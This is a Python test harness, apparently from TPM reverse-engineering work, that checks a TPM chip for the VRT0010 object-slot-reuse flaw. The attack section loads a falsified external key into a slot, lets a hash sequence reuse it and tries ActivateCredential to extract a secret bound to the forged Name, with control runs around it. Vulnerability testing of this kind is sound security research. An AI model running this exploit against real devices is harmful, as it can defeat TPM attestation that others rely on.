#!/usr/bin/env python3
"""B11 v3: SA-006 / VRT0010 object-slot-reuse test (TIS loc0 FIFO via /dev/tpmmmio).

Attack per TCG VRT0010 advisory:
  1. LoadExternal a falsified (attacker-chosen) RSA signing public key
     -> transient slot S.   [params: inPrivate(empty) || inPublic || hierarchy]
  2. FlushContext(S).
  3. HashSequenceStart -> hash sequence reuses slot S.
  4. MakeCredential(EK, secret, Name(falsified)) -> blob bound to falsified Name.
  5. ActivateCredential(ak=S [hashseq], ek=EK, blob, secretOut).
     If the TPM uses the STALE falsified Name from the reused slot, the
     integrity HMAC verify passes and AC returns the secret -> VULNERABLE.

Controls:
  C1 honest AC with a real TPM-created AK (harness sanity, must succeed).
  C3 blob bound to the sequence object's ACTUAL Name (ReadPublic), AC on
     the reused slot (must succeed if AC-on-seqhandle works at all; proves
     attack failure is meaningful).
  C2 blob bound to a random Name, AC on the reused slot (must fail even if
     vulnerable, since stale Name != random Name).

Also folds in B9: 1000x GetRandom(16) archival sample.

Marshaling ground truth (libtpms 0.9.2 descriptors + spec Part 3):
  - LoadExternal params: inPrivate TPM2B_SENSITIVE, inPublic TPM2B_PUBLIC,
    hierarchy TPMI_RH_HIERARCHY. External pub-only objects require
    scheme == TPM_ALG_NULL (else 0x2d2 SCHEME param2, sim-verified).
  - HashSequenceStart params: auth TPM2B_AUTH, hashAlg TPMI_ALG_HASH.
    Framing attempts in order: no-session, pw-session(0 handles),
    pw-session(handle=[PW]), hmac-session(handle=[sess]).

All commands transient/read-only. Sessions held <=2 at a time (chip limit 5).
Log fsync per record (Hard Rule 4).
"""
import hashlib
import importlib.util
import json
import os
import struct
import sys
import time

REPO = "/home/dclavijo/my_code/npct75x-tpm-reverse-engineering"
sys.path.insert(0, REPO)
spec = importlib.util.spec_from_file_location(
    "a6", os.path.join(REPO, "tools/a6_cancel.py"))
a6 = importlib.util.module_from_spec(spec)
spec.loader.exec_module(a6)
from tpm_re.wire import build, decode_rc, password_auth, tpm2b, u16, u32  # noqa: E402

LOG = open("/tmp/opencode/b11_slotreuse.log", "w", buffering=1)
OUT = {}

CC_LOAD_EXTERNAL = 0x00000167
CC_HASHSEQ_START = 0x00000186  # NB: 0x182 is PCR_Extend (libtpms TPMA table)
CC_READPUBLIC = 0x0000016E
CC_GETRANDOM = 0x0000017B
HT_TRANSIENT = 0x80 << 24
HT_HMAC_SESSION = 0x02 << 24
TPM_RS_PW = 0x40000009


def log(msg):
    print(msg, flush=True)
    LOG.write(msg + "\n")
    LOG.flush()
    os.fsync(LOG.fileno())


def rc_of(r):
    if r is None or len(r) < 10:
        return None
    return struct.unpack(">I", r[6:10])[0]


def rc_str(r):
    c = rc_of(r)
    return "None" if c is None else f"{c:#05x} {decode_rc(c)}"


def u32be(b):
    return struct.unpack(">I", b)[0]


def param_off(resp):
    """Offset of first response parameter, skipping response authArea."""
    if resp is None or len(resp) < 10:
        return None
    if resp[0:2] == b"\x80\x02" and len(resp) >= 14:
        return 14 + u32be(resp[10:14])
    return 10


def first_handle(resp):
    off = param_off(resp)
    if off is None or len(resp) < off + 4:
        return None
    return u32be(resp[off:off + 4])


class Tis:
    def __init__(self, fd):
        self.inner = a6.Tis(fd, 0)

    def send(self, cmd, tmo=30.0):
        assert self.inner.request(), "loc0 not granted"
        try:
            st, r = self.inner.send(cmd, tmo=tmo)
            return st, r
        finally:
            self.inner.relinquish()


def parse_cap_handles(r):
    if r is None or rc_of(r) != 0 or len(r) < 19:
        return None
    count = struct.unpack(">I", r[15:19])[0]
    data = r[19:]
    return r[10], [struct.unpack(">I", data[i:i + 4])[0]
                   for i in range(0, 4 * min(count, len(data) // 4), 4)]


def census(tis, ht):
    _st, r = tis.send(a6.cmd_getcap(1, ht, 64))
    p = parse_cap_handles(r)
    return [] if p is None else p[1]


def drain(tis, label):
    for ht, nm in ((HT_TRANSIENT, "transient"), (HT_HMAC_SESSION, "session")):
        hs = census(tis, ht)
        for h in hs:
            st, r = tis.send(a6.cmd_flush(h))
            log(f"  [drain-{label}] flush {nm} {h:#010x}: st={st} rc={rc_str(r)}")
        if hs:
            log(f"  [drain-{label}] {nm} leftovers: {[hex(h) for h in hs]}")


def newsess(tis):
    for _attempt in range(3):
        nc = os.urandom(32)
        _st, r = tis.send(a6.cmd_startauth(nc))
        s, nlast = a6.parse_session(r)
        if s is not None:
            return s, nlast, nc
        log(f"  newsess attempt failed rc={rc_str(r)}")
    return None, None, None


def create_primary(tis, hier, pub, label):
    for attempt in range(3):
        before = set(census(tis, HT_TRANSIENT))
        s, nlast, nc = newsess(tis)
        if s is None:
            log(f"[{label}] no session (attempt {attempt})")
            continue
        cmd = a6.cmd_createprimary(hier, pub, s, nlast, nc)
        t0 = time.monotonic()
        st, r = tis.send(cmd, tmo=90.0)
        dt = time.monotonic() - t0
        h, opub = a6.parse_createprimary(r)
        tis.send(a6.cmd_flush(s))
        log(f"[{label}#{attempt}] st={st} rc={rc_str(r)} dt={dt:.2f}s "
            f"handle={None if h is None else hex(h)} "
            f"resp_len={None if r is None else len(r)}")
        if h is not None:
            return h, opub
        log(f"[{label}#{attempt}] parse failed; resp hex="
            f"{None if r is None else r.hex()}")
        # flush ONLY handles created by this failed attempt (protect EK etc.)
        for nh in set(census(tis, HT_TRANSIENT)) - before:
            st2, r2 = tis.send(a6.cmd_flush(nh))
            log(f"  [retry-cleanup] flush new {nh:#010x}: st={st2} rc={rc_str(r2)}")
    return None, None


def ac_attempt(tis, ak, ek, ak_name, ek_name, blob, secret, label, expect):
    """ActivateCredential with fresh HMAC sessions; retry on TPM_RC_RETRY."""
    rc = None
    got = None
    for attempt in range(3):
        s1, n1, _ = newsess(tis)
        s2, n2, _ = newsess(tis)
        if s1 is None or s2 is None:
            log(f"[{label}] session setup failed")
            return None, None
        a6.ak_name_g = ak_name
        a6.ek_name_g = ek_name
        cmd = a6.cmd_activatecred(ak, ek, blob, secret,
                                  [(s1, os.urandom(32), n1, b""),
                                   (s2, os.urandom(32), n2, b"")])
        t0 = time.monotonic()
        st, r = tis.send(cmd, tmo=90.0)
        dt = time.monotonic() - t0
        rc = rc_of(r)
        got = None
        got14 = None
        if rc == 0:
            off = param_off(r)
            if off is not None and len(r) >= off + 2:
                n = struct.unpack(">H", r[off:off + 2])[0]
                got = r[off + 2:off + 2 + n]
            # diagnostic: fixed off=14 parse (a6 10.88-proven layout)
            if len(r) >= 16:
                n14 = struct.unpack(">H", r[14:16])[0]
                got14 = r[16:16 + n14]
        tis.send(a6.cmd_flush(s1))
        tis.send(a6.cmd_flush(s2))
        log(f"[{label}#{attempt}] st={st} rc={rc_str(r)} dt={dt:.3f}s "
            f"got_match={got == expect} got14_match={got14 == expect} "
            f"resp_len={None if r is None else len(r)}")
        if rc == 0:
            log(f"[{label}#{attempt}] resp={r.hex()}")
            log(f"[{label}#{attempt}] expect={expect.hex()}")
        if rc != 0x922:  # TPM_RC_RETRY -> rebuild with fresh sessions
            break
    return rc, got14


def readpublic_name(tis, h):
    _st, r = tis.send(build(CC_READPUBLIC, b"", handles=u32(h)))
    if r is None or rc_of(r) != 0:
        log(f"[readpublic {h:#x}] rc={rc_str(r)}")
        return None
    off = param_off(r)
    if off is None or len(r) < off + 2:
        return None
    n = struct.unpack(">H", r[off:off + 2])[0]
    off += 2 + n
    if len(r) < off + 2:
        return None
    n = struct.unpack(">H", r[off:off + 2])[0]
    nm = r[off + 2:off + 2 + n]
    log(f"[readpublic {h:#x}] Name={nm.hex()}")
    return nm


def hashseq_start(tis):
    """Try framings in order; return (handle, framing_label)."""
    params = tpm2b(b"") + u16(0x000B)  # auth(empty) || hashAlg SHA-256

    # F1: no session (spec framing, CC 0x186)
    st, r = tis.send(build(CC_HASHSEQ_START, params))
    h = first_handle(r) if rc_of(r) == 0 else None
    log(f"[hashseq F1 nosession] st={st} rc={rc_str(r)} handle="
        f"{None if h is None else hex(h)} resp={None if r is None else r.hex()}")
    if h is not None:
        return h, "F1-nosession"

    # F2: HMAC session, zero command handles (manual framing, tag 0x8002)
    s, nlast, nc = newsess(tis)
    if s is not None:
        entry = None
        cph = hashlib.sha256(u32(CC_HASHSEQ_START) + params).digest()
        import hmac as hmac_mod
        mac = hmac_mod.new(b"", cph + nc + nlast + b"\x01",
                           hashlib.sha256).digest()
        entry = u32(s) + tpm2b(nc) + b"\x01" + tpm2b(mac)
        body = u32(len(entry)) + entry + params
        cmd = struct.pack(">HHI", 0x8002, 10 + len(body),
                          CC_HASHSEQ_START) + body
        st, r = tis.send(cmd)
        tis.send(a6.cmd_flush(s))
        h = first_handle(r) if rc_of(r) == 0 else None
        log(f"[hashseq F2 hmac/0handles] st={st} rc={rc_str(r)} handle="
            f"{None if h is None else hex(h)} resp={None if r is None else r.hex()}")
        if h is not None:
            return h, "F2-hmac-0handles"
    return None, "all-framings-failed"


def main():
    from cryptography.hazmat.primitives.asymmetric import rsa

    fd = os.open("/dev/tpmmmio", os.O_RDWR)
    tis = Tis(fd)
    intf = struct.unpack("<I", os.pread(fd, 4, 0x30))[0]
    sel, lock, crb = a6.iface(intf)
    log(f"INTF_ID={intf:#010x} selector={sel} lock={lock} crb={crb}")
    if sel != 0:
        log("FATAL: not TIS mode")
        os.close(fd)
        return 1
    drain(tis, "start")

    # ---- falsified external AK (attacker-generated) ---------------------
    fkey = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    n_bytes = fkey.public_key().public_numbers().n.to_bytes(256, "big")
    fattrs = 0x00000420  # userWithAuth | sign; fixedTPM/fixedParent/sdo CLEAR
    fpub = (u16(0x0001) + u16(0x000B) + u32(fattrs) + tpm2b(b"")
            + u16(0x0010)                       # symmetric NULL
            + u16(0x0010)                       # scheme NULL (required external)
            + u16(2048) + u32(0)                # keyBits, exponent 0
            + tpm2b(n_bytes))                   # unique = modulus
    fname = a6.name_of(fpub)
    log(f"falsified AK Name={fname.hex()}")
    log(f"falsified AK modulus sha256={hashlib.sha256(n_bytes).hexdigest()}")

    # ---- EK (required) + honest AK (control; optional) ------------------
    ek, ek_pub = create_primary(tis, a6.ENDORSEMENT, a6.PUB_EK, "create-ek")
    if ek is None:
        log("FATAL: EK creation failed")
        OUT["fatal"] = "ek-create-failed"
        cleanup(tis, fd, [])
        save()
        return 1
    ek_name = a6.name_of(ek_pub)
    log(f"EK={ek:#x} Name={ek_name.hex()}")
    log(f"  transient now: {[hex(h) for h in census(tis, HT_TRANSIENT)]}")

    ak, ak_pub = create_primary(tis, a6.ENDORSEMENT, a6.PUB_AK, "create-ak")
    ak_name = a6.name_of(ak_pub) if ak_pub else None
    if ak is not None:
        log(f"AK(honest)={ak:#x} Name={ak_name.hex()}")
    else:
        log("honest AK unavailable; C1 control will be skipped")

    # ---- C1: honest control AC -----------------------------------------
    if ak is not None:
        cred1 = os.urandom(32)
        _st, r = tis.send(a6.cmd_makecred(ek, cred1, ak_name))
        blob1, secret1 = a6.parse_makecred(r)
        log(f"[C1 makecred] rc={rc_str(r)} blob={None if blob1 is None else len(blob1)}B")
        if blob1 is not None:
            rc, got = ac_attempt(tis, ak, ek, ak_name, ek_name, blob1, secret1,
                                 "C1 honest AC", cred1)
            OUT["c1_honest_ac"] = {"rc": None if rc is None else hex(rc),
                                   "match": got == cred1}
        else:
            OUT["c1_honest_ac"] = {"rc": "makecred-fail"}
    else:
        OUT["c1_honest_ac"] = {"rc": "skipped-no-ak"}

    # ---- slot reuse attack ----------------------------------------------
    _st, r = tis.send(build(CC_LOAD_EXTERNAL,
                            tpm2b(b"") + tpm2b(fpub) + u32(a6.OWNER)))
    slot = first_handle(r) if rc_of(r) == 0 else None
    log(f"[loadexternal falsified] rc={rc_str(r)} handle="
        f"{None if slot is None else hex(slot)} resp={None if r is None else r.hex()}")
    OUT["loadexternal"] = {"rc": rc_str(r),
                           "handle": None if slot is None else hex(slot)}
    seq = None
    if slot is None:
        log("LoadExternal failed; attack skipped (B9 still runs)")
    else:
        log(f"  transient now: {[hex(h) for h in census(tis, HT_TRANSIENT)]}")
        _st, r = tis.send(a6.cmd_flush(slot))
        log(f"[flush falsified slot] rc={rc_str(r)}")
        log(f"  transient now: {[hex(h) for h in census(tis, HT_TRANSIENT)]}")

        seq, framing = hashseq_start(tis)
        OUT["hashseq"] = {"handle": None if seq is None else hex(seq),
                          "framing": framing,
                          "reuses_slot": seq == slot}
        log(f"  transient now: {[hex(h) for h in census(tis, HT_TRANSIENT)]}")

        if seq is not None:
            seq_name = readpublic_name(tis, seq)
            OUT["seq_name"] = None if seq_name is None else seq_name.hex()
            OUT["seq_name_is_stale"] = (seq_name == fname)

            # ATTACK: blob bound to falsified Name, AC on reused slot
            cred2 = os.urandom(32)
            _st, r = tis.send(a6.cmd_makecred(ek, cred2, fname))
            blob2, secret2 = a6.parse_makecred(r)
            log(f"[attack makecred] rc={rc_str(r)} blob={None if blob2 is None else len(blob2)}B")
            if blob2 is not None:
                rc, got = ac_attempt(tis, seq, ek, fname, ek_name, blob2, secret2,
                                     "ATTACK AC (stale slot)", cred2)
                OUT["attack_ac"] = {"rc": None if rc is None else hex(rc),
                                    "match": got == cred2}

            # C3 positive control: blob bound to ACTUAL seq Name
            if seq_name is not None:
                cred4 = os.urandom(32)
                _st, r = tis.send(a6.cmd_makecred(ek, cred4, seq_name))
                blob4, secret4 = a6.parse_makecred(r)
                log(f"[C3 makecred] rc={rc_str(r)} blob={None if blob4 is None else len(blob4)}B")
                if blob4 is not None:
                    rc4, got4 = ac_attempt(tis, seq, ek, seq_name, ek_name,
                                           blob4, secret4,
                                           "C3 AC actual-seq-Name", cred4)
                    OUT["c3_actualname_ac"] = {"rc": None if rc4 is None else hex(rc4),
                                               "match": got4 == cred4}

            # C2 negative control: blob bound to random Name on same slot
            cred3 = os.urandom(32)
            rname = u16(0x000B) + os.urandom(32)
            _st, r = tis.send(a6.cmd_makecred(ek, cred3, rname))
            blob3, secret3 = a6.parse_makecred(r)
            log(f"[C2 makecred] rc={rc_str(r)} blob={None if blob3 is None else len(blob3)}B")
            if blob3 is not None:
                rc3, got3 = ac_attempt(tis, seq, ek, rname, ek_name, blob3, secret3,
                                       "C2 AC random-Name on reused slot", cred3)
                OUT["c2_randomname_ac"] = {"rc": None if rc3 is None else hex(rc3),
                                           "match": got3 == cred3}
        else:
            log("HashSequenceStart failed in all framings; attack not run")

    # ---- B9: GetRandom archival -----------------------------------------
    log("== B9: GetRandom archival (1000 x 16B) ==")
    samples = []
    for i in range(1000):
        _st, r = tis.send(build(CC_GETRANDOM, u16(16)), tmo=10.0)
        if r is not None and rc_of(r) == 0 and len(r) >= 12:
            n = struct.unpack(">H", r[10:12])[0]
            samples.append(r[12:12 + n].hex())
        else:
            samples.append(None)
        if (i + 1) % 200 == 0:
            log(f"  ...{i + 1}/1000")
    OUT["getrandom16"] = samples
    ok = sum(1 for s in samples if s is not None)
    uniq = len(set(s for s in samples if s is not None))
    log(f"B9 collected {ok}/1000, unique={uniq}")

    cleanup(tis, fd, [x for x in (ek, ak, seq) if x is not None])
    save()
    log("== DONE ==")
    return 0


def save():
    with open("/tmp/opencode/b11_slotreuse.json", "w") as f:
        json.dump(OUT, f, indent=1)


def cleanup(tis, fd, handles):
    log("== cleanup ==")
    for h in dict.fromkeys(handles):  # dedupe, preserve order
        st, r = tis.send(a6.cmd_flush(h))
        log(f"  flush {h:#x}: st={st} rc={rc_str(r)}")
    drain(tis, "final")
    for cc, nm in ((0x20000213, "213"), (0x20000204, "204"), (0x20000216, "216")):
        _st, r = tis.send(build(cc, b""))
        log(f"  baseline {nm}: rc={rc_str(r)} resp={None if r is None else r.hex()}")
    os.close(fd)


if __name__ == "__main__":
    sys.exit(main())
